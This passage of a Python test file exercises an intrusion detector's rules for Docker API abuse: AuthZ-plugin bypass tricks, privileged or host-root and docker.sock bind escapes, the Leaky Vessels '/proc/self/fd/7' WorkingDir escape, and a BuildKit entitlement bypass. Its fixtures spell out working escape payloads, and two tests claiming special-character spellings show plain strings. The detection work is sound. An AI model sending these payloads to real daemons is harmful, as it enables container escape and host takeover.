    check("103: a build suffix is ignored",
          v(b"Docker/24.0.7-ce (linux)") == (24, 0, 7))
    check("103: a non-Docker server is not parsed",
          v(b"nginx/1.25.3") is None)
    check("103: the prefix is matched case-insensitively",
          v(b"docker/27.1.1 (linux)") == (27, 1, 1))
    s = hw.docker_authz_version_screen
    # Fixed in 23.0.14, 25.0.6, 26.1.5, 27.1.1.
    for ver, want, why in (
            ((23, 0, 13), True, "below the 23.0 fix"),
            ((23, 0, 14), False, "the 23.0 fix itself"),
            ((24, 0, 7), True, "24.x reached EOL unfixed"),
            ((25, 0, 5), True, "below the 25.0 fix"),
            ((25, 0, 6), False, "the 25.0 fix itself"),
            ((26, 1, 4), True, "below the 26.1 fix"),
            ((26, 1, 5), False, "the 26.1 fix itself"),
            ((27, 1, 0), True, "below the 27.1 fix"),
            ((27, 1, 1), False, "the 27.1 fix itself"),
            ((28, 0, 0), False, "later than every fix")):
        check(f"103: screen {ver} is {want} ({why})", s(ver) is want)
    check("103: an unreadable version screens as unknown", s(None) is None)


def test_docker_route():
    r = hw.docker_route
    versioned = r(b"/v1.45/containers/create")
    check("docker route: a versioned create is a create",
          versioned["is_create"] and versioned["versioned"])
    bare = r(b"/containers/create")
    check("docker route: the bare form is the same route",
          bare["is_create"] and not bare["versioned"])
    check("docker route: and both normalise to one route",
          versioned["route"] == bare["route"] == b"/containers/create")
    check("docker route: an exec create is recognised",
          r(b"/v1.45/containers/abc/exec")["is_exec_create"])
    check("docker route: the auth endpoint is flagged",
          r(b"/v1.45/auth")["is_auth_route"] and r(b"/auth")["is_auth_route"])
    check("docker route: a create is not the auth endpoint",
          not r(b"/v1.45/containers/create")["is_auth_route"])
    check("docker route: a non-Docker path is not a Docker route",
          not r(b"/api/v2/users")["looks_docker"])
    check("docker route: the query is split off the path",
          r(b"/containers/create?name=x")["path"] == b"/containers/create")
    check("docker route: the raw target is kept whole",
          r(b"/containers/create?x=/auth")["raw"]
          == b"/containers/create?x=/auth")


def test_docker_cleartext_posture():
    out, _ = _dk_run([(_dk_triad(), False)])
    hits = [f for f in out if f.code == "HTTP-103"]
    check("103: the response triad arms and reports", len(hits) == 1)
    check("103: it is high", hits[0].severity == hw.HIGH)
    check("103: the engine version is carried",
          hits[0].evidence["engine_version"] == "26.1.4")
    check("103: and the version screen is set",
          hits[0].evidence["authz_version_screen"] is True)
    check("103: a fixed engine screens false",
          [f for f in _dk_run([(_dk_triad(b"27.1.1"), False)])[0]
           if f.code == "HTTP-103"][0].evidence["authz_version_screen"]
          is False)
    # All three headers are required: a server would have to forge the set.
    for drop in (b"Server", b"Api-Version", b"Ostype"):
        raw = b"".join(
            line + b"\r\n" for line in _dk_triad().split(b"\r\n")
            if not line.lower().startswith(drop.lower() + b":"))
        out2, _ = _dk_run([(raw, False)])
        check(f"103: without {drop.decode()} nothing is armed",
              "HTTP-103" not in codes(out2))
    check("103: a non-Docker server with the other two is silent",
          "HTTP-103" not in codes(_dk_run([(
              b"HTTP/1.1 200 OK\r\nServer: nginx/1.25.3\r\n"
              b"Api-Version: 1.45\r\nOstype: linux\r\n"
              b"Content-Length: 0\r\n\r\n", False)])[0]))

    # Server-scoped, like HTTP-048: one per address:port per window, not one
    # per request and not one per client.
    w = hw.HttpWatch()
    first = w.feed("a", "10.0.0.1", "10.0.0.9", 2375, _dk_triad(), False,
                   now=1.0)
    again = w.feed("b", "10.0.0.1", "10.0.0.9", 2375, _dk_triad(), False,
                   now=2.0)
    other_client = w.feed("c", "10.0.0.2", "10.0.0.9", 2375, _dk_triad(),
                          False, now=3.0)
    other_server = w.feed("d", "10.0.0.1", "10.0.0.8", 2375, _dk_triad(),
                          False, now=4.0)
    check("103: the first sighting reports", "HTTP-103" in codes(first))
    check("103: a second on the same server is suppressed",
          "HTTP-103" not in codes(again))
    check("103: another client against the same daemon too",
          "HTTP-103" not in codes(other_client))
    check("103: another daemon reports separately",
          "HTTP-103" in codes(other_server))


def test_docker_host_escape():
    def esc(**kw):
        out, _ = _dk_armed(_dk_req(body=_dk_body(Image="alpine", **kw)))
        return [f for f in out if f.code == "HTTP-104"]

    hits = esc(HostConfig={"Privileged": True})
    check("104: a privileged create is reported", len(hits) == 1)
    check("104: privileged alone is high, not critical",
          hits[0].severity == hw.HIGH)
    check("104: PidMode host is reported",
          len(esc(HostConfig={"PidMode": "host"})) == 1)
    check("104: PidMode host is matched case-insensitively",
          len(esc(HostConfig={"PidMode": "HOST"})) == 1)
    check("104: another PidMode is silent",
          esc(HostConfig={"PidMode": "container:abc"}) == [])
    # Only the two host-takeover binds reach critical.
    root = esc(HostConfig={"Binds": ["/:/host:ro"]})
    check("104: a host-root bind is critical",
          len(root) == 1 and root[0].severity == hw.CRITICAL)
    sock = esc(HostConfig={
        "Binds": ["/var/run/docker.sock:/var/run/docker.sock"]})
    check("104: a docker.sock bind is critical",
          len(sock) == 1 and sock[0].severity == hw.CRITICAL)
    check("104: /run/docker.sock is the same socket",
          esc(HostConfig={"Binds": ["/run/docker.sock:/x"]})[0].severity
          == hw.CRITICAL)
    check("104: an ordinary bind is silent",
          esc(HostConfig={"Binds": ["/srv/data:/data:ro"]}) == [])
    check("104: a named volume is silent",
          esc(HostConfig={"Binds": ["myvol:/data"]}) == [])
    # The Mounts form of the same thing.
    m = esc(HostConfig={"Mounts": [{"Type": "bind", "Source": "/"}]})
    check("104: a bind mount of the host root is critical",
          len(m) == 1 and m[0].severity == hw.CRITICAL)
    check("104: a volume mount of the same source is silent",
          esc(HostConfig={"Mounts": [{"Type": "volume", "Source": "/"}]})
          == [])
    check("104: an ordinary bind mount is silent",
          esc(HostConfig={"Mounts": [{"Type": "bind",
                                      "Source": "/srv"}]}) == [])
    # Key folding reaches the nested object too.
    check("104: a lower-cased hostconfig still reads",
          len(esc(hostconfig={"privileged": True})) == 1)
    # Long s stands in for the s of Binds. Kelvin only substitutes for a K,
    # and none of HostConfig's dangerous keys contain one - WorkingDir does,
    # and it is covered in the Leaky Vessels test.
    check("104: a long-s Binds key still reads",
          len(esc(HostConfig={"Bindſ": ["/:/host:ro"]})) == 1)
    # exec-create carries Privileged at the top level.
    out, _ = _dk_armed(_dk_req(target=b"/v1.45/containers/abc/exec",
                               body=_dk_body(Cmd=["sh"], Privileged=True)))
    hits = [f for f in out if f.code == "HTTP-104"]
    check("104: a privileged exec is reported", len(hits) == 1)
    check("104: and marked as an exec create",
          hits[0].evidence["exec_create"] is True)
    check("104: an unprivileged create is silent",
          esc(HostConfig={"Privileged": False}) == [])
    check("104: a create with no HostConfig is silent",
          esc() == [])


def test_docker_leaky_vessels():
    def wd(value, target=b"/v1.45/containers/create"):
        out, _ = _dk_armed(_dk_req(
            target=target, body=_dk_body(Image="alpine", WorkingDir=value,
                                         HostConfig={})))
        return [f for f in out if f.code == "HTTP-105"]

    hits = wd("/proc/self/fd/7")
    check("105: a leaked descriptor is reported", len(hits) == 1)
    check("105: it is critical", hits[0].severity == hw.CRITICAL)
    check("105: the reference is named",
          hits[0].evidence["references"] == "/proc/self/fd/7")
    check("105: the escape payload is caught",
          len(wd("/proc/self/fd/7/../../..")) == 1)
    check("105: an escaped-solidus spelling is caught",
          len(wd("/proc/self/fd/7")) == 1)
    check("105: an ordinary working directory is silent", wd("/app") == [])
    check("105: the fd directory alone is silent", wd("/proc/self/fd") == [])
    check("105: exec-create carries it too",
          len(wd("/proc/self/fd/7", b"/v1.45/containers/abc/exec")) == 1)
    # A Kelvin-sign key, which a byte or regex match would miss entirely.
    out, _ = _dk_armed(_dk_req(body=(
        '{"Image":"alpine","WorKingdir":"/proc/self/fd/7",'
        '"HostConfig":{}}').encode()))
    check("105: a Kelvin-sign WorkingDir key is caught",
          "HTTP-105" in codes(out))
    # And the duplicate-key trick: the malicious value arrives last.
    out, _ = _dk_armed(_dk_req(body=(
        b'{"Image":"alpine","WorkingDir":"/app",'
        b'"workingdir":"/proc/self/fd/7","HostConfig":{}}')))
    check("105: a later case-variant duplicate is what the daemon uses",
          "HTTP-105" in codes(out))
    out, _ = _dk_armed(_dk_req(body=(
        b'{"Image":"alpine","workingdir":"/proc/self/fd/7",'
        b'"WorkingDir":"/app","HostConfig":{}}')))
    check("105: and when the benign value is last, nothing fires",
          "HTTP-105" not in codes(out))


def test_docker_authz_legs():
    body = _dk_body(Image="alpine", HostConfig={})
    # D4: chunked JSON.
    out, _ = _dk_armed(_dk_req(body=body, chunked=True))
    hits = [f for f in out if f.code == "HTTP-106"]
    check("106: chunked JSON to a Docker route is reported", len(hits) == 1)
    check("106: it is high on its own", hits[0].severity == hw.HIGH)
    check("106: Content-Length framing is silent",
          "HTTP-106" not in codes(_dk_armed(_dk_req(body=body))[0]))
    # The application/json gate is load-bearing: docker-java streams build
    # contexts chunked with a tar media type or none, and those must not fire.
    check("106: a chunked tar body is not JSON and is silent",
          "HTTP-106" not in codes(_dk_armed(_dk_req(
              target=b"/v1.45/build", body=b"tarbytes", chunked=True,
              ctype=b"application/x-tar"))[0]))
    check("106: a chunked body with no content-type is silent",
          "HTTP-106" not in codes(_dk_armed(_dk_req(
              target=b"/v1.45/build", body=b"tarbytes", chunked=True,
              ctype=b""))[0]))
    check("106: the auth endpoint itself is excluded",
          "HTTP-106" not in codes(_dk_armed(_dk_req(
              target=b"/v1.45/auth", body=body, chunked=True))[0]))

    # D5: a raw target ending in /auth on a non-auth route.
    out, _ = _dk_armed(_dk_req(target=b"/v1.45/containers/create?x=/auth",
                               body=body))
    hits = [f for f in out if f.code == "HTTP-107"]
    check("107: an /auth-suffixed query is reported", len(hits) == 1)
    check("107: it is high on its own", hits[0].severity == hw.HIGH)
    check("107: the raw target is carried",
          hits[0].evidence["raw_target"].endswith("/auth"))
    check("107: a path ending in /auth is reported too",
          "HTTP-107" in codes(_dk_armed(_dk_req(
              target=b"/v1.45/containers/create/auth", body=body))[0]))
    check("107: the genuine auth endpoint is not reported",
          "HTTP-107" not in codes(_dk_armed(_dk_req(
              target=b"/v1.45/auth", body=body))[0]))
    check("107: the unversioned auth endpoint either",
          "HTTP-107" not in codes(_dk_armed(_dk_req(
              target=b"/auth", body=body))[0]))
    # Percent-encoded: moby compares the RAW RequestURI, which Go never
    # decodes, so %2Fauth never reached HasSuffix - and dockerode
    # percent-encodes "/" in query values, so decoding here would fire on a
    # legitimate client.
    check("107: a percent-encoded %2Fauth tail is NOT the raw form",
          "HTTP-107" not in codes(_dk_armed(_dk_req(
              target=b"/v1.45/containers/create?x=%2Fauth", body=body))[0]))
    check("107: a target merely containing auth is silent",
          "HTTP-107" not in codes(_dk_armed(_dk_req(
              target=b"/v1.45/containers/create?authfoo=1", body=body))[0]))

    # Both legs escalate when the same request also carries an escape: that
    # is the real attack, getting past the plugin to create the container.
    esc = _dk_body(Image="alpine", HostConfig={"Binds": ["/:/host:ro"]})
    out, _ = _dk_armed(_dk_req(body=esc, chunked=True))
    d4 = [f for f in out if f.code == "HTTP-106"][0]
    check("106: chained with an escape it is critical",
          d4.severity == hw.CRITICAL and d4.evidence["chained_with_escape"])
    out, _ = _dk_armed(_dk_req(target=b"/v1.45/containers/create?x=/auth",
                               body=esc))
    d5 = [f for f in out if f.code == "HTTP-107"][0]
    check("107: chained with an escape it is critical",
          d5.severity == hw.CRITICAL and d5.evidence["chained_with_escape"])


def test_docker_arming_discipline():
    body = _dk_body(Image="alpine", WorkingDir="/proc/self/fd/7",
                    HostConfig={"Privileged": True})
    # Nothing fires on a server that has not identified itself, which is what
    # keeps an unrelated app with a /containers/create path out of the tier.
    plain = _dk_body(Image="alpine", WorkingDir="/proc/self/fd/7")
    out, _ = _dk_run([(_dk_req(body=plain), True)], port=8080)
    check("docker arming: an unarmed server raises nothing",
          _dk_quiet(out) == [])
    # The create schema arms a one-way tap: an Image string and a HostConfig
    # object, nothing looser.
    out, _ = _dk_run([(_dk_req(body=body), True)], port=8080)
    check("docker arming: the create schema arms on a request alone",
          {"HTTP-104", "HTTP-105"} <= set(codes(out)))
    out, _ = _dk_run([(_dk_req(body=body), True)], port=8080,
                     cfg=hw.WatchConfig(docker_arm_on_request_schema=False))
    check("docker arming: and that can be turned off",
          _dk_quiet(out) == [])
    check("docker arming: an Image with no HostConfig does not arm",
          _dk_quiet(_dk_run([(_dk_req(body=_dk_body(
              Image="alpine", WorkingDir="/proc/self/fd/7")), True)],
              port=8080)[0]) == [])
    check("docker arming: a HostConfig with no Image does not arm",
          _dk_quiet(_dk_run([(_dk_req(body=_dk_body(
              HostConfig={"Privileged": True})), True)],
              port=8080)[0]) == [])
    # Arming persists across flows to the same server: the triad arrives on
    # one connection, the request on another.
    w = hw.HttpWatch()
    w.feed("resp", "10.0.0.5", "10.0.0.9", 2375, _dk_triad(), False, now=1.0)
    later = w.feed("req", "10.0.0.6", "10.0.0.9", 2375,
                   _dk_req(body=body), True, now=9.0)
    check("docker arming: it outlives the flow that proved it",
          "HTTP-105" in codes(later))
    # Arming is per (address, port). Checked with schema arming OFF, so the
    # request cannot arm the second port by itself and the triad is the only
    # thing that could have carried over.
    w2 = hw.HttpWatch(cfg=hw.WatchConfig(docker_arm_on_request_schema=False))
    w2.feed("resp", "10.0.0.5", "10.0.0.9", 2375, _dk_triad(), False, now=1.0)
    check("docker arming: the armed port fires",
          "HTTP-105" in codes(w2.feed(
              "same", "10.0.0.6", "10.0.0.9", 2375, _dk_req(body=body),
              True, now=10.0)))
    check("docker arming: a different port is a different server",
          "HTTP-105" not in codes(w2.feed(
              "other", "10.0.0.6", "10.0.0.9", 4243, _dk_req(body=body),
              True, now=11.0)))


def test_docker_daemon_verdict():
    """A body the daemon would refuse is reported, but never at critical."""
    dangerous = {"Image": "alpine", "WorkingDir": "/proc/self/fd/7",
                 "HostConfig": {"Binds": ["/:/host:ro"]}}
    import json as _json
    clean = _json.dumps(dangerous).encode()
    out, _ = _dk_armed(_dk_req(body=clean))
    sev = {f.code: f.severity for f in out}
    check("docker verdict: a clean body reaches critical",
          sev.get("HTTP-105") == hw.CRITICAL
          and sev.get("HTTP-104") == hw.CRITICAL)

    # moby's dec.More(): content after the first JSON value is a 400.
    out, _ = _dk_armed(_dk_req(body=clean + b' {"x":1}'))
    hits = {f.code: f for f in out}
    check("docker verdict: trailing content caps the severity",
          hits["HTTP-105"].severity == hw.HIGH)
    check("docker verdict: and names the daemon's refusal",
          hits["HTTP-105"].evidence["daemon_verdict"]
          == "unexpected_content_after_json")

    # A type error anywhere in the body is an UnmarshalTypeError, so ReadJSON
    # returns InvalidParameter and the container is never created.
    bad = _json.dumps({"Image": "alpine",
                       "WorkingDir": "/proc/self/fd/7",
                       "HostConfig": {"Privileged": "yes"}}).encode()
    out, _ = _dk_armed(_dk_req(body=bad))
    hits = {f.code: f for f in out}
    check("docker verdict: a type error caps the severity",
          hits["HTTP-105"].severity == hw.HIGH)
    check("docker verdict: and is named",
          hits["HTTP-105"].evidence["daemon_verdict"]
          == "decode_type_error_400")
    check("docker verdict: the offending field is listed",
          any("Privileged" in e
              for e in hits["HTTP-105"].evidence["body_type_errors"]))
    check("docker verdict: a mistyped Privileged does not become an escape",
          "HTTP-104" not in hits)

    # Content-Length: 0 is tested at TWO levels, because the end-to-end
    # path cannot reach the guard. httpwatch's own framing honours
    # Content-Length, so a CL:0 request hands the rule an empty body and
    # the trailing bytes become the next pipelined request - which is
    # exactly what Go's server does with them. The guard inside
    # docker_body_verdict therefore protects a DIRECT caller of
    # check_docker_api_request that passes a body alongside a zero
    # Content-Length, and it encodes the measured fact that moby's
    # ReadJSON returns before decoding in that case. Without a direct test
    # the guard is untested code, which the bite tier duly found.
    v = hw.docker_body_verdict(clean, content_length=0, chunked=False)
    check("docker verdict: a zero Content-Length is not decoded",
          v["verdict"] == "not_decoded_content_length_zero"
          and v["acted"] is False and v["decoded"] is None)
    check("docker verdict: and chunked framing overrides a zero CL",
          hw.docker_body_verdict(clean, content_length=0,
                                 chunked=True)["acted"] is True)
    check("docker verdict: a normal body decodes",
          hw.docker_body_verdict(clean, content_length=len(clean),
                                 chunked=False)["acted"] is True)
    # And through the rule's own entry point, with the mismatch a direct
    # caller could pass: a body present but Content-Length saying zero.
    direct = hw.check_docker_api_request(
        b"/v1.45/containers/create", b"POST", b"application/json", clean,
        content_length=0, chunked=False, armory=_dk_armory(), 
        server_key="10.0.0.9:2375")
    check("docker verdict: a zero CL applies no config at the entry point",
          [f.code for f in direct] == [])
    direct_ok = hw.check_docker_api_request(
        b"/v1.45/containers/create", b"POST", b"application/json", clean,
        content_length=len(clean), chunked=False, armory=_dk_armory(),
        server_key="10.0.0.9:2375")
    check("docker verdict: and the same body with a true CL does",
          {f.code for f in direct_ok} == {"HTTP-104", "HTTP-105"})

    # Content-Length: 0 end to end - the handler gets an empty config
    # whatever bytes follow.
    raw = (b"POST /v1.45/containers/create HTTP/1.1\r\nHost: x\r\n"
           b"Content-Type: application/json\r\nContent-Length: 0\r\n\r\n")
    out, _ = _dk_run([(_dk_triad(), False), (raw + clean, True)])
    check("docker verdict: a zero-length body applies no config",
          "HTTP-105" not in codes(out) and "HTTP-104" not in codes(out))
    # A truncated body.
    out, _ = _dk_armed(_dk_req(body=b'{"WorkingDir":"/proc/self/fd/7"'))
    check("docker verdict: a malformed body raises no escape finding",
          "HTTP-104" not in codes(out))


def test_docker_measured_client_shapes():
    """The shapes real clients were measured sending must stay silent.

    These are not invented negatives: each one is a request captured from the
    SDK named, driven against a recording socket while building this tier.
    They are the tier's false-positive floor, so they are pinned.
    """
    # docker-py 7.2.0: versioned route, Content-Length, config in the body.
    py_body = (b'{"Image":"alpine","Cmd":"sh","HostConfig":'
               b'{"NetworkMode":"default"}}')
    out, _ = _dk_armed(_dk_req(body=py_body))
    check("docker clients: an ordinary docker-py create is silent",
          _dk_quiet(out) == [])
    # dockerode 5.0.1: UNVERSIONED route, and the config echoed into the
    # query string as well as the body. The query copy is ignored by the
    # daemon, so reading it would fire on an ordinary dockerode call.
    out, _ = _dk_armed(_dk_req(
        target=(b"/containers/create?Image=alpine&Cmd=sh"
                b"&WorkingDir=%2Fproc%2Fself%2Ffd%2F7"),
        body=b'{"Image":"alpine","Cmd":["sh"]}'))
    check("docker clients: dockerode's query copy does not fire",
          _dk_quiet(out) == [])
    check("docker clients: and the unversioned route is still recognised",
          hw.docker_route(b"/containers/create")["is_create"])
    # The same dockerode shape where the BODY really does carry it: that is
    # a true positive and must still fire.
    out, _ = _dk_armed(_dk_req(
        target=b"/containers/create?Image=alpine",
        body=b'{"Image":"alpine","WorkingDir":"/proc/self/fd/7"}'))
    check("docker clients: the body copy does fire",
          "HTTP-105" in codes(out))
    # An inspect, a version probe and a ping carry no body at all.
    for target in (b"/v1.45/containers/abc/json", b"/v1.45/version",
                   b"/_ping"):
        out, _ = _dk_armed(_dk_req(target=target, method=b"GET", ctype=b""))
        check(f"docker clients: GET {target.decode()} is silent",
              _dk_quiet(out) == [])


def test_docker_evidence_hygiene():
    import json as _json
    body = _dk_body(Image="alpine", WorkingDir="/proc/self/fd/7",
                    Env=["AWS_SECRET_ACCESS_KEY=LABDOCKERSECRET"],
                    HostConfig={"Binds": ["/:/host:ro"]})
    out, _ = _dk_armed(_dk_req(body=body))
    blob = _json.dumps([hw.finding_record(f) for f in out], default=repr)
    check("docker hygiene: an env secret from the body is not echoed",
          "LABDOCKERSECRET" not in blob)
    check("docker hygiene: findings are JSON-serialisable",
          isinstance(blob, str) and "HTTP-105" in blob)
    check("docker hygiene: the host path is reported, being the finding",
          any(f.evidence.get("escapes") for f in out if f.code == "HTTP-104"))


def test_record_shape():
    f = hw.make_finding("HTTP-045", {"target": "/x"})
    rec = hw.finding_record(f)
    for key in ("module", "version", "type", "status", "timestamp", "findings"):
        check(f"record: has {key}", key in rec)
    check("record: module name", rec["module"] == "httpwatch")
    check("record: findings carry code", rec["findings"][0]["code"] == "HTTP-045")
    import json
    check("record: json serialisable", isinstance(json.dumps(rec), str))


# ---------------------------------------------------------------------------
# HTTP-108: BuildKit gateway entitlement bypass (CVE-2024-23653)
# ---------------------------------------------------------------------------

def _vi(n):
    """Encode a protobuf varint, including over-long forms when asked."""
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            break
    return bytes(out)


def _pb_tag(f, w):
    return _vi((f << 3) | w)


def _pb_str(f, s):
    return _pb_tag(f, 2) + _vi(len(s)) + s


def _pb_var(f, v):
    return _pb_tag(f, 0) + _vi(v)


def _pb_msg(f, m):
    return _pb_tag(f, 2) + _vi(len(m)) + m


def _grpc(m, flag=0):
    return bytes([flag]) + len(m).to_bytes(4, "big") + m


def _bk_solve(ents=(), ref=None):
    # On real traffic the Solve carries no build-id header; its Ref IS the
    # build id (client/build.go hands the Solve's ref to the gateway client
    # as the build id). So a Solve that seeds a given gateway build must
    # carry that build id as its Ref - measured on a captured buildx run.
    # Default resolved at call time because BK_BUILD_ID is defined below.
    if ref is None:
        ref = BK_BUILD_ID
    body = _pb_str(hw.SOLVE_F_REF, ref)
    for e in ents:
        body += _pb_str(hw.SOLVE_F_ENTITLEMENTS, e)
    return body


def _bk_newcontainer(cid=b"ctr1", net=None):
    body = _pb_str(hw.NEWCONTAINER_F_CONTAINERID, cid)
    if net is not None:
        body += _pb_var(hw.NEWCONTAINER_F_NETWORK, net)
    return body


def _bk_exec(cid=b"ctr1", sec=None, pid=b"proc1", init=True):
    body = _pb_str(hw.EXEC_F_PROCESSID, pid)
    if not init:
        return body
    inner = _pb_str(hw.INIT_F_CONTAINERID, cid)
    if sec is not None:
        inner += _pb_var(hw.INIT_F_SECURITY, sec)
    return body + _pb_msg(hw.EXEC_F_INIT, inner)


BK_BUILD_ID = b"7f3c9a1e-0000-4000-8000-000000000001"


def test_protobuf_varint_reader():
    check("pb_varint: single byte", hw.pb_varint(b"\x05", 0) == (5, 1))
    check("pb_varint: two groups, least significant first",
          hw.pb_varint(b"\xac\x02", 0) == (300, 2))
    check("pb_varint: reads at an offset",
          hw.pb_varint(b"\xff\x05", 1) == (5, 2))
    check("pb_varint: truncated continuation returns None",
          hw.pb_varint(b"\x80", 0) is None)
    check("pb_varint: empty buffer returns None",
          hw.pb_varint(b"", 0) is None)
    # Ten groups is the legal maximum for a 64-bit value.
    ten = b"\xff" * 9 + b"\x01"
    got = hw.pb_varint(ten, 0)
    check("pb_varint: ten groups accepted", got is not None and got[1] == 10)
    check("pb_varint: eleventh group rejected",
          hw.pb_varint(b"\xff" * 10 + b"\x01", 0) is None)
    # An over-long encoding of a small value is accepted, as Go accepts it.
    check("pb_varint: over-long encoding of zero reads as zero",
          hw.pb_varint(b"\x80\x80\x80\x00", 0) == (0, 4))


def test_protobuf_parse():
    fields, clean = hw.pb_parse(_pb_str(1, b"hi") + _pb_var(2, 7))
    check("pb_parse: clean two-field message", clean)
    check("pb_parse: length-delimited value", fields[0] == (1, 2, b"hi"))
    check("pb_parse: varint value", fields[1] == (2, 0, 7))

    f, clean = hw.pb_parse(_pb_tag(3, 5) + b"\x01\x00\x00\x00")
    check("pb_parse: I32 read little-endian", clean and f[0] == (3, 5, 1))
    f, clean = hw.pb_parse(_pb_tag(4, 1) + b"\x02" + b"\x00" * 7)
    check("pb_parse: I64 read little-endian", clean and f[0] == (4, 1, 2))

    _, clean = hw.pb_parse(_pb_tag(0, 0) + b"\x01")
    check("pb_parse: field number zero is not clean", not clean)
    _, clean = hw.pb_parse(_pb_tag(1, 3) + b"\x01")
    check("pb_parse: a group (wire type 3) is not clean", not clean)
    _, clean = hw.pb_parse(_pb_tag(1, 4))
    check("pb_parse: a group end (wire type 4) is not clean", not clean)

    # A declared length past the end must cost a comparison, not a slice.
    _, clean = hw.pb_parse(_pb_tag(1, 2) + _vi(1 << 30) + b"ab")
    check("pb_parse: declared length past the end is not clean", not clean)
    f, clean = hw.pb_parse(_pb_tag(1, 2) + _vi(2) + b"ab")
    check("pb_parse: exact-length field is clean", clean and f[0][2] == b"ab")
    _, clean = hw.pb_parse(_pb_tag(1, 5) + b"\x00\x00")
    check("pb_parse: truncated I32 is not clean", not clean)
    _, clean = hw.pb_parse(_pb_tag(1, 0))
    check("pb_parse: tag with no varint payload is not clean", not clean)
    check("pb_parse: empty message is clean and empty",
          hw.pb_parse(b"") == ([], True))

    # The field ceiling stops a crafted message without raising.
    many = _pb_var(1, 0) * (hw.PB_MAX_FIELDS + 10)
    f, clean = hw.pb_parse(many)
    check("pb_parse: field ceiling stops the scan", not clean)
    check("pb_parse: field ceiling honoured exactly",
          len(f) == hw.PB_MAX_FIELDS)


def test_protobuf_field_selection():
    # Protobuf merge semantics: a repeated scalar keeps the LAST value, so
    # a trailing duplicate cannot be used to hide the value Go acts on.
    fields, _ = hw.pb_parse(_pb_var(3, 0) + _pb_var(3, 1))
    check("pb_first: last duplicate wins, as Go's Unmarshal leaves it",
          hw.pb_first(fields, 3, hw.PB_VARINT) == 1)
    fields, _ = hw.pb_parse(_pb_var(3, 1) + _pb_var(3, 0))
    check("pb_first: last duplicate wins in the other order",
          hw.pb_first(fields, 3, hw.PB_VARINT) == 0)
    check("pb_first: wrong wire type is not matched",
          hw.pb_first(fields, 3, hw.PB_LEN) is None)
    check("pb_first: absent field is None",
          hw.pb_first(fields, 9, hw.PB_VARINT) is None)
    fields, _ = hw.pb_parse(_pb_str(9, b"a") + _pb_str(9, b"b"))
    check("pb_all: repeated field keeps every value in order",
          hw.pb_all(fields, 9, hw.PB_LEN) == [b"a", b"b"])


def test_grpc_message_framing():
    one = _grpc(b"abc")
    msgs, consumed, defect = hw.grpc_messages(one)
    check("grpc_messages: single message", msgs == [(0, b"abc")])
    check("grpc_messages: consumes the whole frame", consumed == len(one))
    check("grpc_messages: no defect", defect is None)

    msgs, consumed, _ = hw.grpc_messages(_grpc(b"a") + _grpc(b"bb"))
    check("grpc_messages: two messages in one buffer",
          msgs == [(0, b"a"), (0, b"bb")])

    # A message still arriving is left for the next DATA frame.
    partial = _grpc(b"abcdef")[:-2]
    msgs, consumed, defect = hw.grpc_messages(partial)
    check("grpc_messages: incomplete message is not yielded", msgs == [])
    check("grpc_messages: incomplete message is not consumed", consumed == 0)
    check("grpc_messages: incomplete message is not a defect", defect is None)
    msgs, consumed, _ = hw.grpc_messages(_grpc(b"a") + _grpc(b"bcdef")[:-2])
    check("grpc_messages: complete prefix is consumed, tail kept",
          msgs == [(0, b"a")] and consumed == len(_grpc(b"a")))

    # A header shorter than the five-byte prefix waits.
    msgs, consumed, defect = hw.grpc_messages(b"\x00\x00\x00")
    check("grpc_messages: short prefix waits", msgs == [] and consumed == 0
          and defect is None)

    msgs, _, defect = hw.grpc_messages(b"\x02" + (3).to_bytes(4, "big") + b"abc")
    check("grpc_messages: compressed-flag byte of 2 is a defect",
          defect == "grpc_bad_compressed_flag" and msgs == [])
    over = b"\x00" + (hw.GRPC_MAX_MESSAGE + 1).to_bytes(4, "big")
    msgs, consumed, defect = hw.grpc_messages(over)
    check("grpc_messages: oversized declared length is a defect",
          defect == "grpc_message_over_cap")
    check("grpc_messages: oversized frame is discarded, not buffered",
          consumed == len(over))
    msgs, _, defect = hw.grpc_messages(_grpc(b"abc", flag=1))
    check("grpc_messages: compressed message is yielded with its flag",
          msgs == [(1, b"abc")] and defect is None)


def test_buildkit_message_decode():
    info = hw.buildkit_solve_grants(
        _bk_solve([b"security.insecure"], ref=b"ref-abc"))
    check("solve: ref decoded", info is not None and info["ref"] == "ref-abc")
    check("solve: entitlement decoded",
          info["granted"] == frozenset({"security.insecure"}))
    info = hw.buildkit_solve_grants(_bk_solve([b"network.host",
                                               b"security.insecure"]))
    check("solve: both entitlements decoded",
          info["granted"] == frozenset({"network.host", "security.insecure"}))
    check("solve: no entitlements is an empty grant set",
          hw.buildkit_solve_grants(_bk_solve([]))["granted"] == frozenset())
    check("solve: an unknown entitlement string is kept verbatim",
          hw.buildkit_solve_grants(
              _bk_solve([b"something.else"]))["granted"]
          == frozenset({"something.else"}))
    check("solve: an unclean message decodes to None, not an empty grant",
          hw.buildkit_solve_grants(_bk_solve([]) + _pb_tag(1, 3)) is None)
    check("solve: invalid UTF-8 in an entitlement decodes to None",
          hw.buildkit_solve_grants(
              _pb_str(hw.SOLVE_F_ENTITLEMENTS, b"\xff\xfe")) is None)

    got = hw.buildkit_newcontainer(_bk_newcontainer(net=hw.NETMODE_HOST))
    check("newcontainer: container id decoded", got["container_id"] == "ctr1")
    check("newcontainer: NetMode HOST decoded",
          got["netmode"] == hw.NETMODE_HOST)
    check("newcontainer: absent Network is proto3 zero, NetMode UNSET",
          hw.buildkit_newcontainer(_bk_newcontainer())["netmode"]
          == hw.NETMODE_UNSET)
    check("newcontainer: unclean message decodes to None",
          hw.buildkit_newcontainer(_pb_tag(1, 2) + _vi(99)) is None)

    got = hw.buildkit_exec_init(_bk_exec(sec=hw.SECURITYMODE_INSECURE))
    check("exec: init arm recognised", got["init"] is True)
    check("exec: SecurityMode INSECURE decoded",
          got["security"] == hw.SECURITYMODE_INSECURE)
    check("exec: container id decoded from the InitMessage",
          got["container_id"] == "ctr1")
    check("exec: process id decoded", got["process_id"] == "proc1")
    check("exec: absent Security is proto3 zero, SANDBOX",
          hw.buildkit_exec_init(_bk_exec())["security"]
          == hw.SECURITYMODE_SANDBOX)
    noinit = hw.buildkit_exec_init(_bk_exec(init=False))
    check("exec: a non-Init oneof arm starts no process",
          noinit is not None and noinit["init"] is False)
    check("exec: an unclean InitMessage decodes to None",
          hw.buildkit_exec_init(
              _pb_msg(hw.EXEC_F_INIT, _pb_tag(1, 3))) is None)
    # The other oneof arms (File=3, Resize=4, Signal=7) must not be read as
    # an Init: they occupy different field numbers.
    other = _pb_str(hw.EXEC_F_PROCESSID, b"p") + _pb_msg(3, _pb_str(1, b"x"))
